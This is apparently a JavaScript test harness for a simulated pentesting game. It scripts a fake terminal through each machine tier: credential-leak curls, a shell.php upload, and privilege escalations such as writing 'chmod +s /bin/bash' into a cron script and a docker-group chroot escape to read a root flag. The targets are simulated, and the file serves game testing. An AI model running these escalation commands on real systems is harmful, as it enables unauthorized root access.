// Checks every Open Range machine tier runs an engagement of that tier, with its own privesc and flag.
const fs = require('fs'), path = require('path'), vm = require('vm');
const root = path.join(__dirname, '..');
const store = new Map();
const A = { cur: 'cyber', toast() { }, cyberBank: null, api: async () => ({ books: [] }) };
const ctx = {
  A, console, Math, Date, JSON, Array, Object, String, Number, Boolean, RegExp, Error, Map, Set,
  URL, URLSearchParams, Promise, parseInt, parseFloat, isNaN, isFinite,
  encodeURIComponent, decodeURIComponent,
  btoa: s => Buffer.from(String(s), 'binary').toString('base64'),
  atob: s => Buffer.from(String(s), 'base64').toString('binary'),
  setTimeout: () => 1, clearTimeout() { }, setInterval: () => 1, clearInterval() { },
  localStorage: { getItem: k => store.has(k) ? store.get(k) : null, setItem: (k, v) => store.set(k, String(v)), removeItem: k => store.delete(k) },
  ls: { get: (k, d) => store.has(k) ? store.get(k) : d, set: (k, v) => store.set(k, String(v)) }
};
ctx.self = ctx.window = ctx.globalThis = ctx;
ctx.document = { addEventListener() { }, createElement: () => ({ style: {}, classList: { add() { }, remove() { } }, setAttribute() { }, appendChild() { } }) };
ctx.TerminalPlayground = { shells: [], splitTop: (text, seps) => String(text).split(seps[0]).map(p => p.trim()).filter(Boolean) };
vm.createContext(ctx);
for (const f of ['web/js/cyber-dark-leaks.js', 'web/js/cyber-user-pcs.js', 'web/js/cyber-dark-web.js', 'web/js/cyber-web-universe.js', 'web/js/cyber-flags.js', 'web/js/terminal-pentest.js']) {
  vm.runInContext(fs.readFileSync(path.join(root, f), 'utf8'), ctx, { filename: f });
}
const W = A.cyberWeb, TP = ctx.TerminalPlayground;
W.ensure();
const fail = [];
const check = (c, m) => { if (!c) fail.push(m); };
const tierWant = { easy: 'sudo-python', medium: 'suid-find', hard: 'writable-cron', extreme: 'docker-group' };
const seen = {};
for (let n = 1; n <= 400 && Object.keys(seen).length < 4; n++) {
  const m = W.range.machine(n);
  if (!tierWant[m.tier] || seen[m.tier]) continue;
  seen[m.tier] = n;
  const site = W.range.siteFor(n);
  TP.setPentestLibraries([{ title: site.brand, name: site.host, host: site.host, ip: m.ip, cyberSite: site }]);
  const p = TP.makePentest({ prompt: () => 'kali@pentest:~$ ' });
  p.run('target 1');
  const st = p.run('depth');
  check(new RegExp('TIER\\s+' + m.tier).test(st), 'tier display ' + m.tier + ' -> ' + st.slice(0, 120));
  check(st.includes(tierWant[m.tier]), 'privesc matches tier ' + m.tier + ' -> ' + st.slice(0, 160));
  const leak = site.sec.credPath || site.sec.secretPath || site.sec.leaks[0].path;
  const lk = p.run('curl -s http://' + site.host + leak);
  check(String(lk).includes(site.adminPass), 'range machine leak ' + m.tier);
  p.run('curl -s "http://' + site.host + (site.sec.loginPath || '/login') + '?u=' + encodeURIComponent(site.adminLogin) + '&p=' + encodeURIComponent(site.adminPass) + '"');
  const staff = p.run('curl -s http://' + site.host + site.adminPath);
  check(String(staff).includes(m.flag), 'range machine flag ' + m.tier + ' ' + m.host);
  p.run('curl -X POST "http://' + site.host + '/upload?file=shell.php"');
  p.run('shell');
  p.run('sudo -l');
  if (m.tier === 'easy') p.run('sudo /usr/bin/python3 -c pass');
  if (m.tier === 'medium') p.run('sudo apt-get update');
  if (m.tier === 'hard') { p.run('echo "chmod +s /bin/bash" > /opt/backup.sh'); p.run('wait'); }
  if (m.tier === 'extreme') p.run('docker run -v /:/mnt alpine chroot /mnt /bin/sh');
  const rootFlag = p.run('cat /root/flag.txt');
  check(/FLAG\{root_/.test(rootFlag), 'range machine root ' + m.tier + ' -> ' + String(rootFlag).slice(0, 80));
  p.run('exit');
}
console.log('machines', seen);
console.log('FAILURES', fail.length);
console.log(fail.join('\n'));

process.exitCode = fail.length ? 1 : 0;
